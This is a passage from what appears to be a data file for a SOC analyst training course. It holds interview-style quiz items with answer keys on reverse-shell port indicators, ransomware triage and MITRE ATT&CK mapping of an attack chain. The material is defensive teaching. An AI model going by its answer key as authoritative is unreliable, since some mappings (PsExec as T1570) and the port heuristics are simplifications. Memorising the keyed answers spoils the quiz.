            incorrect: 'Good interviewers want: 1) What the events mean, 2) Security implication, 3) What you\'d do next. Don\'t just define the IDs — explain the investigation.'
          }
        },
        learningOutcome: 'Answer technical interview questions with investigation context'
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Technical Question 2 — Network Protocols',
        instruction: 'Interviewer: "You see internal traffic from a workstation to an external IP on port 4444. Why is this concerning?"',
        validation: {
          type: 'select',
          options: [
            { id: 'correct', label: 'Port 4444 is the default port for Metasploit reverse shells. Outbound traffic to an external IP on this port strongly suggests a compromised host with an active reverse shell — the attacker has command-line access.', isCorrect: true },
            { id: 'partial', label: 'Port 4444 is unusual and should be investigated', isCorrect: false },
            { id: 'wrong', label: 'Port 4444 is used for normal web traffic', isCorrect: false },
            { id: 'generic', label: 'Any outbound traffic to external IPs is suspicious', isCorrect: false }
          ],
          feedback: {
            correct: 'Perfect! You identified the specific threat (Metasploit reverse shell), explained why it\'s dangerous (attacker has command-line access), and demonstrated knowledge that goes beyond just "it\'s suspicious."',
            incorrect: 'Port 4444 is specifically associated with Metasploit reverse shells. Knowing common attack tool ports (4444, 5555, 8080, 1337) shows real SOC knowledge.'
          }
        },
        learningOutcome: 'Demonstrate specific threat knowledge in interviews'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Scenario Question — Triage Under Uncertainty',
        instruction: 'Interviewer: "You receive a CRITICAL alert for ransomware behavior on a production server. You\'re 70% confident it\'s real. The server handles payment processing. What do you do?"',
        validation: {
          type: 'select',
          options: [
            { id: 'escalate_contain', label: '"For a potential ransomware on a payment server, I escalate immediately even at 70% confidence. The business risk of NOT acting (encrypted payment system, PCI compliance violation) far outweighs the disruption of a false alarm. I would isolate the server, notify L2/IR, and continue investigating in parallel."', isCorrect: true },
            { id: 'investigate_more', label: '"I would investigate until I\'m 100% sure before taking action"', isCorrect: false },
            { id: 'close', label: '"70% isn\'t enough to act — I would monitor and wait"', isCorrect: false },
            { id: 'ask_manager', label: '"I would ask my manager what to do"', isCorrect: false }
          ],
          feedback: {
            correct: 'Outstanding answer! You demonstrated: risk-based decision making, understanding of business impact, confidence to act under uncertainty, and proper escalation. This is exactly what hiring managers want to hear.',
            incorrect: 'For CRITICAL threats on high-value assets, the cost of NOT acting >> cost of a false alarm. "When in doubt about critical threats, escalate and investigate in parallel."'
          }
        },
        learningOutcome: 'Demonstrate risk-based decision making in scenario interviews'
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Behavioral Question — Handling Mistakes',
        instruction: 'Interviewer: "Tell me about a time you closed an alert as a false positive, but it turned out to be real. How did you handle it?"',
        validation: {
          type: 'select',
          options: [
            { id: 'honest', label: '"I\'d acknowledge the error, immediately reopen the investigation, document what I missed, escalate if needed, and then analyze WHY I misclassified — was it insufficient evidence checking, confirmation bias, or a gap in my knowledge? I\'d use this as a learning opportunity to improve my investigation checklist."', isCorrect: true },
            { id: 'deny', label: '"That has never happened to me"', isCorrect: false },
            { id: 'blame', label: '"The SIEM rule was poorly written, it wasn\'t my fault"', isCorrect: false },
            { id: 'minimal', label: '"I would fix it"', isCorrect: false }
          ],
          feedback: {
            correct: 'Excellent! Honest, takes ownership, focuses on root cause, and emphasizes learning. This demonstrates maturity and growth mindset — exactly what SOC teams need.',
            incorrect: 'Interviewers ask this to test honesty, ownership, and learning ability. The best answer: acknowledge, fix, analyze root cause, and improve your process.'
          }
        },
        learningOutcome: 'Handle behavioral interview questions with maturity and self-awareness'
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'MITRE ATT&CK Application',
        instruction: 'Interviewer: "Map this attack scenario to MITRE ATT&CK:\n\nEmployee receives email → Opens attachment → Macro runs PowerShell → Downloads tool → Runs whoami and net user → Uses PsExec to access another host → Creates scheduled task"',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'ia', label: 'Initial Access: T1566.001 — Spearphishing Attachment', isCorrect: true },
            { id: 'exec', label: 'Execution: T1059.001 — PowerShell', isCorrect: true },
            { id: 'disc', label: 'Discovery: T1033/T1087 — System/Account Discovery', isCorrect: true },
            { id: 'lat', label: 'Lateral Movement: T1570 — Lateral Tool Transfer (PsExec)', isCorrect: true },
            { id: 'persist', label: 'Persistence: T1053.005 — Scheduled Task', isCorrect: true },
            { id: 'privesc', label: 'Privilege Escalation: T1068 — Exploitation for Privilege Escalation', isCorrect: false }
          ],
          feedback: {
            correct: 'Perfect MITRE mapping! You identified all 5 techniques in the attack chain. This demonstrates practical ATT&CK knowledge that goes beyond memorization.',
            incorrect: 'Map each action: email (T1566.001), PowerShell (T1059.001), whoami/net (T1033/T1087), PsExec (T1570), schtasks (T1053.005). No privilege escalation was described.'
          }
        },
        learningOutcome: 'Apply MITRE ATT&CK framework in interview contexts'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Interview Assessment — Complete',
        instruction: 'You have completed the SOC L1 interview simulation.\n\nAssessment areas:\n✓ Technical Knowledge — Windows events, network protocols, tools\n✓ Investigation Methodology — Evidence-based reasoning\n✓ Judgment — Risk-based decisions under uncertainty\n✓ Communication — Clear, structured answers with reasoning\n✓ MITRE ATT&CK — Practical technique mapping\n✓ Self-Awareness — Honest about mistakes, focused on growth\n\nYou have completed the SHADOWXLAB SOC L1 Training Program.\nYou are ready for the SOC floor.',
        learningOutcome: 'Demonstrate SOC L1 readiness through interview performance',
        terminalOutput: [
          '[PROGRAM] ═══════════════════════════════════════',
          '[PROGRAM] SHADOWXLAB SOC L1 TRAINING — COMPLETE',
          '[PROGRAM] ═══════════════════════════════════════',
          '[PROGRAM] All 19 modules completed',
          '[PROGRAM] Interview readiness: CONFIRMED',
          '[PROGRAM] Status: JOB READY',
          '[PROGRAM] Achievement: SOC Analyst L1 🎓',
          '[PROGRAM] Congratulations, Analyst!'
        ]
      }
    ]
  }
];
